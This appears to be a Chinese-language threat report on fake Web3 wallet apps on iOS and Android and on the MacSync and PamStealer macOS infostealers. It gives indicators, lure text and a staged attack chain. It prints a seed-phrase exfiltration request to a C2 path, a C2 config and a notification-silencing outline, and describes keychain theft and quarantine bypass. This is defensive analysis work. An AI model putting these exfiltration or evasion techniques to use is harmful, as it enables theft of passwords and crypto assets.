# [事件] 滥用TestFlight与企业签名分发假Web3钱包及macOS_PamStealer双弹窗窃密

* **攻击类型**：凭据窃取（Credential Phishing）/ 假应用签名侧载与应用商店投毒 / 原生假系统密码弹窗（PAM 实密校验）与加密货币助记词劫持
* **活跃时间与地区**：2021 年初至 2026 年 9 月持续演进（Sophos 2022 年 3 月与 2026 年 3 月披露；ESET 2024 年 8 月披露；Kaspersky 2026 年 4 月披露；Jamf Threat Labs 2026 年 7 月及 9 月披露） · 面向全球 iOS、Android 及 macOS 加密资产持有者、开发者及中文区 App Store 用户 · 定量指标：
  * **iOS FakeWallet（2025 年秋–2026 年 3 月）**：Kaspersky 在中国区 App Store 发现 **26 款** 仿冒主流钱包的钓鱼应用（含带占位功能的马甲应用），至少关联 **7 个** 恶意 IPA、**6 个** 恶意 Dylib、**1 个** React Native 应用及 **2 个** Android 样本
  * **macOS MacSync ClickFix（2025 年 11 月–2026 年 2 月）**：2025 年 12 月恶意着陆页 `stats.php` 统计显示复制恶意命令的点击数分别于 12 月 15 日达 **3,512 次**、12 月 18 日达 **18,100 次**、12 月 22 日达 **29,180 次**（分析 URL 样本超 2,000 个）；2026 年 2 月感染集群波及比利时、印度及南北美洲
  * **iOS CryptoRom（2021–2024）**：单名受害者损失从 **\$20,000**、**\$100,000** 至退休金与贷款合计 **\$1,004,000**（被索要 **\$625,000** 所谓 20% 盈利税）不等
* **涉事软件与样本**：
  * **iOS / Android 侧仿冒钱包与投资盘**：`BTCBOX`、`BitFury`、`RobinHand`（仿冒 `Robinhood`）、`UBS global + binance`、`MetaMask`、`Ledger`（`Ledger Wallet` / `Ledger Live`）、`Trust Wallet`、`Coinbase`、`TokenPocket`、`imToken`、`Bitpie`；分发途径含 Apple TestFlight 公开测试（上限 10,000 人）、企业描述文件（Enterprise Provisioning Profile）、Super Signature、iOS WebClips 与 App Store 马甲包（内嵌游戏/计算器/任务计划等占位功能）
  * **iOS 恶意家族与样本哈希**：
    * `HEUR:Trojan-PSW.IphoneOS.FakeWallet.*` / `HEUR:Trojan.IphoneOS.FakeWallet.*`（关联 `SparkKitty` 模块）；恶意动态库 `libokexHook.dylib`、`libDevBitpieProDylib.dylib`
    * 既往归档关联篡改版钱包 SHA-256：`Bitpie` `0b60c44749b43147d40547b438b8ccb50717b319ef20d938ab59f0079d1ba57c`、`MetaMask` `3f82ba5ab3c3e9b9ddeaa7c33c670ce806a5e72d409c813ff7328434e2054e6d`、`TokenPocket` `a092c7dd0e9def1c87fb8819cb91b4ece26b140e60e5ad637768113733541c2b`
    * Kaspersky 披露 MD5：IPA `4126348d783393dd85ede3468e48405d`、`b639f7f81a8faca9c62fd227fef5e28c`、`d48b580718b0e1617afc1dec028e9059`、`bafba3d044a4f674fc9edc67ef6b8a6b`、`79fe383f0963ae741193989c12aefacc`、`8d45a67b648d2cb46292ff5041a5dd44`、`7e678ca2f01dc853e85d13924e6c8a45`；Dylib `be9e0d516f59ae57f5553bcc3cf296d1`、`fd0dc5d4bba740c7b4cc78c4b19a5840`、`7b4c61ff418f6fe80cf8adb474278311`、`8cbd34393d1d54a90be3c2b53d8fc17a`、`d138a63436b4dd8c5a55d184e025ef99`、`5bdae6cb778d002c806bb7ed130985f3`；React Native `84c81a5e49291fe60eb9f5c1e2ac184b`；钓鱼 HTML `19733e0dfa804e3676f97eff90f2e467`；Android `8f51f82393c6467f9392fb9eb46f9301`、`114721fbc23ff9d188535bd736a0d30e`
    * FakeWallet 下载与 C2 域名：`gxzhrc[.]cn`、`appstoreios[.]com`、`crypto-stroe[.]cc`、`yjzhengruol[.]com`、`6688cf.jhxrpbgq[.]com`、`139.180.139[.]209`、`xz.apps-store[.]im`、`ntm0mdkzymy3n.oukwww[.]com`、`lahuafa[.]com`、`ulbcl[.]com`、`api.npoint[.]io`、`siyangoil[.]com`、`ahroar[.]com`；C2：`kkkhhhnnn[.]com/api/open/postByTokenpocket`、`helllo2025[.]com/api/open/postByTokenpocket`、`sxsfcc[.]com/api/open/postByTokenpocket`、`iosfc[.]com/ledger/ios/Rsakeycatch.php`、`nmu8n[.]com/tpocket/ios/Rsakeyword.php`、`zmx6f[.]com/btp/ios/receiRsakeyword.php`、`api.dc1637[.]xyz`
  * **macOS 侧恶意家族、仿冒载体与域名**：
    * `MacSync Stealer`（仿冒 OpenAI Atlas 浏览器、ChatGPT 共享对话引导页、`Ledger Wallet.app` / `Ledger Live.app` 补丁投毒）：域名 `sites.google.com`、2025-12 集群 `get-mactech[.]com`、`getmaclab[.]com`、`getmacnow[.]com`、`imaclife[.]com`、`insta-macer[.]com`、`instmac[.]com`、`mac-faster[.]com`、`mac-fast[.]com`、`mac-space[.]com`、`macfixnow[.]com`、`mymachub[.]com`、`mymacsoft[.]com`、`jmpbowl.[top|xyz]`
    * `PamStealer` 一代（2026-07 披露，Rust Mach-O）：仿冒 `Maccy` 剪贴板工具，钓鱼站 `maccyapp[.]com`，载体 `Maccy.dmg` / `Maccy.scpt`，落地伪装为 `~/Library/Application Support/com.apple.finder.core/Finder.app`（及 `com.apple.finder.monitor`、`Software Update.app` under `com.apple.security.daemon`），C2 `https://avenger-sync[.]live/api/sync`，区块链 RPC `eth.drpc.org`、`ethereum-rpc.publicnode[.]com`
    * `PamStealer` Wavel 变体（2026-09 披露，Swift Mach-O `r8afup9un0`，内部项目名 `MacClient`）：仿冒多链钱包 `Wavel`，钓鱼站 `hxxps://wavel[.]app`，下载 `hxxps://y32me8[.]com/Wavel.dmg`（`.scpt` / `Wavel.applescript`），解密器 `pkgunpack` 与载荷 `CoreUpdate.pkg.enc` 托管于 `wavel.apple03cloudstore[.]com`，落地 `Finder.app` + LaunchAgent `com.apple.finder.agent`
  * **本地关联实测样本（`PamStealer` / `Maccy.dmg`）**：
    * SHA-256：`a149325ec7771f578278fe4503d33ead3687854d095f508f7f618e40ce97ff44`（归档 `PamStealer.zip` 内含 `Maccy` 942,880 B arm64 Mach-O 与 `Maccy.dmg` 307,332 B；`signing_id=avenger_agent-bacc7f3ef1dfcbdb`，ad-hoc 签名）
    * 本地样本归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/PamStealer_a149325ec7771f57.zip`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（交友杀猪盘、商店马甲占位与搜索竞价投毒）

* **行为序列与强迫交互**：
  1. **iOS CryptoRom 社交/约会软件引流（2021–2024）**：诈骗团伙在交友应用、社交网络寻找目标，或群发看似随机的 WhatsApp 投资交易建议短信，先建立信任并承诺高额回报。随后引导 iPhone 用户点击伪造为 App Store 的钓鱼网页、iOS WebClips 描述文件或 `TestFlight` 公开内测链接（最高可容纳 10,000 名外部测试员且仅需初始代码审核，被灰产“TestFlight Signature”服务批量贩卖），安装假冒 `BTCBOX`、`BitFury`、`RobinHand` 等应用。
  2. **iOS FakeWallet 中国区 App Store 搜索投毒（2025 年秋–2026 年 3 月）**：针对中国大陆 Apple ID 无法直接下载部分主流加密钱包的地域限制，攻击者使用近似图标与拼写仿冒名称（Typosquatting）在 App Store 上架 **26 款** 钓鱼或待激活马甲应用（内嵌小游戏、计算器或任务清单等合法占位功能绕过上架审查），并在搜索结果排名靠前，甚至直接在应用内推广横幅谎称官方钱包已在 App Store 下架。
  3. **macOS ClickFix / PamStealer 搜索引擎广告与仿冒开源工具站（2025 年 11 月–2026 年 9 月）**：
     * 在 `MacSync` 战役中，攻击者购买 Google 搜索竞价广告（Sponsored Links），在用户搜索 `chatgpt atlas` 或清理 Mac 指南时将 `sites.google.com` 仿冒站或公开分享的 ChatGPT 合法对话链接置顶，再从对话页导流至高仿 GitHub/Apple 安装界面。
     * 在 `PamStealer` 战役中，攻击者架设高仿开源剪贴板工具官网 `maccyapp[.]com`（使用希腊/西里尔同形异义字符伪装 `"Maccy"`）与多链钱包官网 `hxxps://wavel[.]app`，诱导用户点击 `"Download for macOS"` 下载恶意 `.dmg` 镜像（`Maccy.dmg`、`Wavel.dmg`）。
* **真实诱骗原话 / 界面文案**：

> **【iOS App Store 钓鱼马甲包应用内横幅（Kaspersky 披露原文）】**
> * 宣称正版官方钱包 `"unavailable in the App Store"`（“在 App Store 中不可用”），并引导用户通过当前应用内置通道下载。
>
> **【macOS ClickFix 高仿安装页面引流文案（Sophos 披露原文）】**
> * 页面标题：`"macOS Application Download — Terminal & DMG Options"`（“macOS 应用下载 — 终端与 DMG 选项”）、`"Download for macOS — DMG or via bash"`（“下载 macOS 版 — DMG 或通过 bash”）
> * 说明文案：`"Get the latest macOS application using DMG installer or terminal command installation method"`（“使用 DMG 安装器或终端命令安装方式获取最新 macOS 应用”）
> * 诱骗指令文本：`"For experienced users"`（“面向有经验的用户”）、`"How to open Terminal on Mac"`（“如何在 Mac 上打开终端”）
>
> **【macOS Wavel 假钱包站按钮文案（Jamf 披露原文）】**
> * `"Download for macOS"`（“下载 macOS 版”）

#### 阶段 2：诱导进入与侧载/隔离属性绕过

* **行为序列与强迫交互**：
  1. **iOS 侧跳转高仿 App Store 并安装企业描述文件**：打开 App Store 马甲包后，程序自动在浏览器打开伪造的 App Store 下载页（如 `xz.apps-store[.]im` 等），引导用户下载安装携带 **企业签名描述文件（Enterprise Provisioning Profile）** 的重打包恶意钱包 IPA；若受害者此前未触发拦截，部分场景引导用户进入系统设置手动信任该企业级开发者证书。重打包钱包使用独立 Bundle ID 或覆盖安装，可与合法应用共存。
  2. **macOS ClickFix 诱导复制粘贴恶意终端命令**：高仿安装页以分步教程诱导用户在聚焦检索中搜索 `"Terminal"`，粘贴经过 Base64+Gzip 混淆的 `curl` 命令并输入本机密码执行，从而直接绕过 Gatekeeper 与 XProtect 检查。
  3. **macOS `PamStealer` 利用编译态 `.scpt` + Script Editor 绕过隔离属性**：
     * `Maccy.dmg` 内置 `Maccy.scpt`，`Wavel.dmg` 内置仅保留 `.scpt` 扩展名的无主文件名文件（由于 Finder 默认隐藏扩展名，显示为普通文档）。
     * 用户双击后自动由系统原生 `Script Editor`（脚本编辑器）打开；文件顶部仅展示一段伪装品牌说明与操作引导，恶意 JXA 代码则藏于下方大量空行之后。
     * 用户按界面提示按下 **`⌘+R`** 或点击 **`▶ Run`** 按钮，即便文件仍带有 `com.apple.quarantine` 隔离属性，Script Editor 也会直接执行内嵌 JXA：一代 `Maccy` 变体通过 `NSURLSession`（不派生 `curl`/`zsh`）下载 Rust Mach-O 至 `~/Library/Application Support/com.apple.finder.core/Finder.app` 并执行 `codesign -fs - --deep`；三代 `Wavel` 变体将 24,868 字符 Base64 管道传入 `/bin/zsh -s`（`daemon_function & ; exit 0` 断代），下载 `pkgunpack` 并主动执行 `xattr -cr` 清除隔离属性及 `codesign -fs - --deep` 自签名，同时向 `BackgroundTaskManagementAgent`、`BTMNotificationAgent` 和 `NotificationCenter` 发送 **`SIGSTOP` 冻结后再 `launchctl bootstrap` 注册后台项并循环 `SIGKILL`**，彻底静音系统“已添加后台登录项”弹窗提醒！
* **真实诱骗原话 / 界面文案**：

> **【macOS ClickFix 终端粘贴引导原话（Sophos 披露原文）】**
> * `"Spotlight Search"`（“聚焦搜索”）→ `"Type Terminal and press Return"`（“输入 Terminal 并按回车”）→ `"paste the command"`（“粘贴该命令”）→ `"Enter your device password"`（“输入你的设备密码”）→ `"Press Command"`（“按下 Command 键”）→ `"confirm the installation"`（“确认安装”）
>
> **【macOS PamStealer `.scpt` 引导弹窗与顶部诱饵原文转述（Jamf 披露）】**
> * `Maccy.scpt` 与 `Wavel` 的 `.scpt` 安装器界面及文件首行提示用户双击图标并按下 `⌘+R`（或点击 `▶ Run` 运行按钮），宣称该操作用于为 Wavel 安装必需组件并自动配置依赖项（`"installs required components for Wavel and automatically configures dependencies"`）。

#### 阶段 3：端内强迫交互、PAM 真校验双弹窗与助记词诱骗

* **行为序列与强迫交互**：
  1. **iOS 热钱包无感钩取与冷钱包拟真弹窗诱骗（FakeWallet）**：
     * 针对热钱包（`Coinbase`、`Trust Wallet`、`MetaMask`、`TokenPocket`、`Bitpie`、`imToken`），恶意动态库（如 `libokexHook.dylib`）通过 `+[Class load]` 或在可执行文件 `__text` 段前注入自定义 `__hook` 节，劫持助记词界面 `RecoveryPhraseViewController` 的 `viewDidLoad` 或 `WalletCore` 校验方法，直接从子视图中抓取用户创建/导入钱包时的助记词。
     * 针对冷钱包（`Ledger`），由于私钥离线存放于硬件中，恶意模块在遍历视图层命中 `add-account-cta` 或含 `$` 的余额界面时，先根据按钮文本识别系统语言，待用户进入添加账户或买卖币页面时弹出本地化“安全检查”欺诈提醒，点击后打开伪装原生风格的本地网页 `verify.html`（或 React Native 植入页面 `MnemonicVerifyScreen`），内置 2,048 词 BIP-39 词库自动补全功能诱骗用户输入全部助记词。
  2. **macOS `PamStealer` 双重假系统弹窗 + 延迟 40 分钟完全磁盘访问诱导**：
     * **第一弹窗（PAM 实密校验假授权框）**：二阶段木马（Rust 或 Swift `MacClient.AuthPromptWindow`）调用原生 AppKit `NSAlert` 渲染高仿系统授权框，预填当前用户名并要求输入开机密码。木马不派生 `dscl`/`security`/`osascript` 子进程，而是直接在当前进程内链接 `libpam`（`pam_start` / `pam_authenticate` / `pam_end` 或导出函数 `_pam_verify_login`）向系统 PAM `"login"` 服务本地校验密码真伪；**若用户输入错误或留空，弹窗立即重新聚焦输入框并循环重弹，直至交出真实开机口令**。
     * **第二弹窗（假 Gatekeeper 损坏掩护框）**：一旦拿到正确密码并完成持久驻留，木马立即自己弹出一个高仿 Gatekeeper 的 `"damaged and can't be opened"` 假损坏错误框，诱使受害者误以为软件安装包损坏并将其拖入废纸篓，实则后台早已完成驻留。
     * **第三弹窗（延迟 40 分钟的假 Finder 完全磁盘访问框）**：一代 `Maccy` 变体在运行时并非立刻索权，而是等待随机时长（实测最长可达 **40 分钟**）后才弹出带有真实 `Finder` 图标的假系统提示框，谎称 `"Finder"` 失去对受保护数据的访问权限，诱导点击 `"Open Settings"` 直达“系统设置 → 完全磁盘访问权限”列表并手动勾选伪装为 `"Finder"` 的恶意 `Finder.app`。
* **真实诱骗原话 / 界面文案**：

> **【iOS FakeWallet 冷钱包安全核验转述话术（Kaspersky 披露）】**
> * 根据应用语言自动适配本地化钓鱼告警，提示用户必须通过 `"security check"`（“安全检查”），引导打开内嵌助记词校验页输入恢复短语。
>
> **【macOS PamStealer 第一弹窗：PAM 真校验假系统密码框（Jamf 披露原文）】**
> * `Maccy` 变体：`"Maccy wants to make changes. Enter your password to allow this"`（“Maccy 想要进行更改。输入您的密码以允许此操作”）
> * `Wavel` 变体：`"macOS wants to make changes"`（“macOS 想要进行更改”）
>
> **【macOS PamStealer 第二弹窗：假 Gatekeeper 损坏掩护框（Jamf 披露原文）】**
> * `"'Maccy' is damaged and can't be opened. You should move it to the Trash"`（“‘Maccy’已损坏，无法打开。您应该将它移到废纸篓。”）
> * `Wavel` 变体：`"damaged and can't be opened"`（“已损坏，无法打开”）
>
> **【macOS PamStealer 第三弹窗：延迟假 Finder 索权框（Jamf 披露原文）】**
> * 弹窗提示 `"Finder"` 已失去对受保护数据的访问权限（`"lost access to protected data"`），底部提供 `"Open Settings"`（“打开设置”）按钮。

#### 阶段 4：窃密、盗刷、钥匙串解锁与持久化收割

* **行为序列与强迫交互**：
  1. **iOS 助记词加密外传与多端收割**：`FakeWallet` 将截取或诱骗取得的助记词拼接后使用 RSA（PKCS #1）加密并 Base64 编码，通过 HTTP POST 传回 C2（如 `/api/open/postByTokenpocket`、`/ledger/ios/Rsakeycatch.php`），React Native 变体还会写入 `verify-wallet-status.json`、`verify-wallet-config.json` 与 `verify-wallet-pending.json` 保证断网重传。
  2. **macOS 钥匙串解锁、17 款浏览器与钱包木马化补丁**：
     * `PamStealer` 拿到真实密码后，通过 `Security.framework`（`_SecItemCopyMatching`）以及 `/usr/bin/security unlock-keychain`、`set-generic-password-partition-list` 解锁并直接复制 `~/Library/Keychains/login.keychain-db`；生成 13 个每浏览器专用辅助程序 `Helper_<Browser>Storage.app/Contents/MacOS/KcHelper` 绕过跨应用钥匙串 ACL 弹窗，通杀 Chrome（4 通道）、Brave、Edge、Vivaldi、Opera/GX、Chromium、Firefox、Arc、Zen、Waterfox、LibreWolf、Yandex 及 CocCoc 共 **17 款浏览器**；同时轮询 `pbpaste`（每 10–30 秒一次）窃取剪贴板，甚至调用 `dscl . -read ... JPEGPhoto` 连同受害者系统头像照片一并打包外传。
     * `MacSync` 在扫描到 `/Applications/Ledger Wallet.app` 或 `/Applications/Ledger Live.app` 后，下载恶意 `app.asar` 与 `Info.plist`，注入助记词外传脚本后重新 ad-hoc 签名并替换本地真实 Electron 资源包，实现持久盗币。
     * `PamStealer` 三代部署 4 层防清除修复机制（`com.apple.finder.agent` 每 15 秒自启、`.repair-run` + `.sysnotif-backup.tgz` 本地离线恢复、`~/.zshrc` 钩子与全局 Git `core.hooksPath` 钩子）。

#### 阶段 5：CryptoRom 提现锁死补税与“维权追损”二次收割（适用 iOS 投资盘场景）

* **行为序列与强迫交互**：
  1. **后台虚增收益与小额放行**：在 `CryptoRom` 假交易应用中，后台操盘手可任意修改账户余额（如将界面总资产虚增至 **400 万美元以上**），初期故意放行小额本金提现以建立信任，随后“恋人”或“导师”鼓动大额加仓甚至谎称愿“借钱”助其冲刺收益。
  2. **20% 盈利税锁死提现与假借贷压榨**：当受害者申请大额提现时，应用与内部“客服”聊天框立刻冻结账户，要求先缴纳高达盈利额 20% 的所谓“税费”（如投资 \$1,004,000 被索要 \$625,000 税款，或被要求缴纳 \$6,000 付费会员费），甚至由假恋人声称自己借出的资金也遭冻结、愿垫付最高 \$300,000 以逼迫受害者继续借贷转账。
  3. **二次追损诈骗（Recovery Scams）**：部分受害者发觉受骗并在社交论坛求助后，又被冒充区块链资金追回专家的次生诈骗分子以同样话术二次收割。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Sophos 披露 CryptoRom 提现冻结与假借贷话术）】**
> * 应用内“客服”与诈骗分子告知受害者账户已被冻结，在缴纳相当于总收益 20% 的税款（或高额付费会员费）之前无法提现，并威胁若不按期缴纳，其全部投资本金与收益将被税务机关没收。
> * 当受害者资金枯竭时，假冒恋人宣称自己借给受害者的资金同样遭到冻结，提出愿意“出借”部分税款（最高 30 万美元），催促受害者自行筹措其余款项以解冻账户。

---

### 真实样本静态逆向与代码对抗特征

* **iOS FakeWallet 逆向与外传特征（Kaspersky 披露）**：
  * **热钱包接口钩取与 C2 外传协议**：通过 Mach-O Load Command 注入 `libokexHook.dylib` 或在 `__text` 段前嵌入 `__hook` 节，劫持 `RecoveryPhraseViewController` 的 `viewDidLoad` 或 `WalletCore` 助记词校验函数，将助记词用 RSA（PKCS #1）加密并 Base64 编码后按如下接口外传：
```http
POST <c2_domain>/api/open/postByTokenPocket?ciyu=<base64_encoded_encrypted_mnemonics>&code=10001&ciyuType=1&wallet=ledger
```
  * **冷钱包配置文件与多阶段外传队列**：恶意植入 `Ledger` 的配置文件指明助记词接收接口：
```json
{
  "url": "hxxps://iosfc[.]com/ledger/ios/Rsakeycatch.php",
  "code": "10001",
  "login-url": "hxxps://xxx[.]com",
  "login-code": "88761"
}
```
* **macOS `PamStealer` 演进代码特征（Jamf Threat Labs 披露 + 本地实样 `a149325ec7771f57`）**：
  * **BTM 通知静默（Wavel 变体 `zsh` 投递器）**：通过 `SIGSTOP` 暂停后台管理与通知中心进程后再注册 `LaunchAgent`，随即循环 `SIGKILL` 彻底消灭“已添加后台项目”通知：
```bash
# 注册前先冻结通知相关进程
BackgroundTaskManagementAgent; BTMNotificationAgent; NotificationCenter -> SIGSTOP
launchctl bootstrap gui/<UID> .../com.apple.finder.agent.plist
# 注册后循环强杀三个进程直至退出
```
  * **服务端密钥协商解密链（Wavel 变体 `pkgunpack`）**：每次运行调用 `pkgunpack genkey` 生成临时 X25519 密钥对，向 `/v1/loader/dek` 发送 `{"eph_pub_b64":"...","nonce":"<ts>-<rand>-<PID>"}` 获取 `SNWK1` 封装的 DEK，与内置服务端公钥 `I6VuXPzLJfPEXgVRO5ycNXdMWHWvMAkrLMV6OpEuwDw=` 及域分离符 `"sn-dek-wrap-v1"` 经 SHA-256 + AES-256-GCM 解密 `SNP1` 载荷。
  * **Swift `MacClient`（`r8afup9un0`）与本地实测 `Maccy`（`a149325ec7771f57`）实证符号特征**：
    * Swift 变体导出 `_MacClient_main`、`_pam_verify_login`、`_kc_grab_storage_item`、`_sqlite_backup_database`，直接链接 `libpam.2.dylib` 与 `libsqlite3.dylib`，不派生 `dscl`/`osascript` 校验口令；利用 `NSBundle.mainBundle.bundleURL` 加载 `Contents/Resources/Helpers/Helper_<Browser>Storage.app/Contents/MacOS/KcHelper` 并经环境变量 `KC_PASS`、`KC_STAGING`、`KC_SERVICE`、`KC_ACCOUNT` 传参读取浏览器钥匙串。
    * **本地实样 `PamStealer/Maccy`（SHA-256 `a149325ec7771f578278fe4503d33ead3687854d095f508f7f618e40ce97ff44`）**：实测 942,880 字节 arm64 Mach-O，CodeDirectory `signing_id=avenger_agent-bacc7f3ef1dfcbdb`（`adhoc=true`、无正式证书与特权声明），链接 `libpam.2` 与 `AppKit` / `Security.framework`，导入 `_pam_start`、`_pam_authenticate`、`_NSPasteboardTypeString`、`_NSPasteboardTypeFileURL` 与完整 `_sqlite3_*` 符号集，内层 `Maccy.dmg` 含拖拽诱导背景图且无内嵌脚本。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Sophos: CryptoRom Swindlers Abuse Apple TestFlight & WebClips to Target iPhone Users (2023/2024)](https://www.sophos.com/en-us/blog/cryptorom-bitcoin-swindlers-continue-to-target-vulnerable-iphone-and-android-users)
  * [ESET Research: Phishing in iOS Standalone PWA Applications (2024-08)](https://www.eset.com/blog/en/research/be-careful-what-you-pwish-for-phishing-in-pwa-applications)
  * [Sophos: Evil Evolution — ClickFix, MacSync & Trojanized Ledger Live on macOS (2026-03)](https://www.sophos.com/en-us/blog/evil-evolution-clickfix-and-macos-infostealers)
  * [Kaspersky Securelist: FakeWallet Cryptostealer Campaigns Targeting iOS Users (2026-04)](https://securelist.com/fakewallet-cryptostealer-ios-app-store/119474)
  * [Jamf Threat Labs: PamStealer — macOS Infostealer Abusing Compiled AppleScript & PAM Verification (2026-07)](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust)
  * [Jamf Threat Labs: PamStealer Wavel Variant Silencing BTM Notifications on macOS (2026-09)](https://www.jamf.com/blog/pamstealer-wavel-macos-infostealer)
* **真实下载样本**：
  * `PamStealer` / `Maccy.dmg`（Objective-See 收录）| SHA-256：`a149325ec7771f578278fe4503d33ead3687854d095f508f7f618e40ce97ff44`
  * 本地归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/PamStealer_a149325ec7771f57.zip`
